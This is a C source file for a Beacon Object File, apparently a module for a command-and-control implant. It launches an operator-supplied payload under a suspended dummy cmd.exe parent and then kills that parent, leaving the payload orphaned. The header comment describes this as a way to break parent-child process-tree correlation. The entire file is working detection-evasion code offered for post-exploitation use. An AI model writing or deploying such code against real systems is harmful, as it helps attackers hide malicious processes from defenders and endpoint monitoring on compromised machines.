/*
 * bof-parentless <command> [args]
 *
 * Create a short-lived dummy process, use it as the parent of the payload via
 * PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, then terminate the dummy immediately.
 * The payload is left running with a parent PID that no longer exists, which
 * breaks simple parent-child process-tree correlation.
 *
 * This goes beyond bof-ppidspoof (which lets the operator choose a live
 * parent).  The dummy is a suspended cmd.exe and never executes.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static BOOL spawn_with_parent(HANDLE parent, const char *cmdline,
                              PROCESS_INFORMATION *pi)
{
    STARTUPINFOEXA si;
    LPPROC_THREAD_ATTRIBUTE_LIST attrs = NULL;
    SIZE_T size = 0;
    BOOL ok;

    bof_memzero(&si, sizeof(si));
    bof_memzero(pi, sizeof(*pi));
    si.StartupInfo.cb = sizeof(si);

    KERNEL32$InitializeProcThreadAttributeList(NULL, 1, 0, &size);
    attrs = (LPPROC_THREAD_ATTRIBUTE_LIST)KERNEL32$VirtualAlloc(
                NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!attrs) return FALSE;
    if (!KERNEL32$InitializeProcThreadAttributeList(attrs, 1, 0, &size)) {
        KERNEL32$VirtualFree(attrs, 0, MEM_RELEASE);
        return FALSE;
    }
    if (!KERNEL32$UpdateProcThreadAttribute(attrs, 0,
            PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &parent, sizeof(parent),
            NULL, NULL)) {
        KERNEL32$DeleteProcThreadAttributeList(attrs);
        KERNEL32$VirtualFree(attrs, 0, MEM_RELEASE);
        return FALSE;
    }
    si.lpAttributeList = attrs;

    ok = KERNEL32$CreateProcessA(NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_NO_WINDOW,
            NULL, NULL, (LPSTARTUPINFOA)&si, pi);

    KERNEL32$DeleteProcThreadAttributeList(attrs);
    KERNEL32$VirtualFree(attrs, 0, MEM_RELEASE);
    return ok;
}

void go(char *args, int alen)
{
    datap parser;
    char *cmd = "", *extra = "";
    int clen = 0, elen = 0;
    char cmdline[2048];
    char dummy_cmd[] = "cmd.exe /c ping -n 30 127.0.0.1 >nul";
    STARTUPINFOA si;
    PROCESS_INFORMATION dummy, target;

    BeaconDataParse(&parser, args, alen);
    cmd = BeaconDataExtract(&parser, &clen);
    extra = BeaconDataExtract(&parser, &elen);
    if (!cmd || !cmd[0]) {
        BeaconPrintf(CALLBACK_ERROR, "usage: parentless <command> [args]\n");
        return;
    }
    bof_strncpy(cmdline, cmd, sizeof(cmdline));
    if (extra && extra[0]) {
        bof_strncat(cmdline, " ", sizeof(cmdline) - bof_strlen(cmdline) - 1);
        bof_strncat(cmdline, extra, sizeof(cmdline) - bof_strlen(cmdline) - 1);
    }

    bof_memzero(&si, sizeof(si));
    bof_memzero(&dummy, sizeof(dummy));
    bof_memzero(&target, sizeof(target));
    si.cb = sizeof(si);

    if (!KERNEL32$CreateProcessA(NULL, dummy_cmd, NULL, NULL, FALSE,
            CREATE_SUSPENDED | CREATE_NO_WINDOW, NULL, NULL, &si, &dummy)) {
        bof_error_win32("CreateProcess(dummy)", KERNEL32$GetLastError(),
                        "cannot create the disposable parent");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ orphaned process ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] dummy parent PID: %lu (suspended)\n",
                 (unsigned long)dummy.dwProcessId);

    if (!spawn_with_parent(dummy.hProcess, cmdline, &target)) {
        bof_error_win32("CreateProcess(payload)", KERNEL32$GetLastError(),
                        "cannot create the payload with the dummy parent");
        KERNEL32$TerminateProcess(dummy.hProcess, 0);
        KERNEL32$CloseHandle(dummy.hThread);
        KERNEL32$CloseHandle(dummy.hProcess);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] payload PID: %lu\n",
                 (unsigned long)target.dwProcessId);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] command: %s\n", cmdline);

    if (KERNEL32$TerminateProcess(dummy.hProcess, 0))
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[+] dummy parent terminated; payload is orphaned\n");
    else
        bof_error_win32("TerminateProcess(dummy)", KERNEL32$GetLastError(),
                        "the dummy parent will exit when its ping finishes");

    KERNEL32$CloseHandle(target.hThread);
    KERNEL32$CloseHandle(target.hProcess);
    KERNEL32$CloseHandle(dummy.hThread);
    KERNEL32$CloseHandle(dummy.hProcess);
}
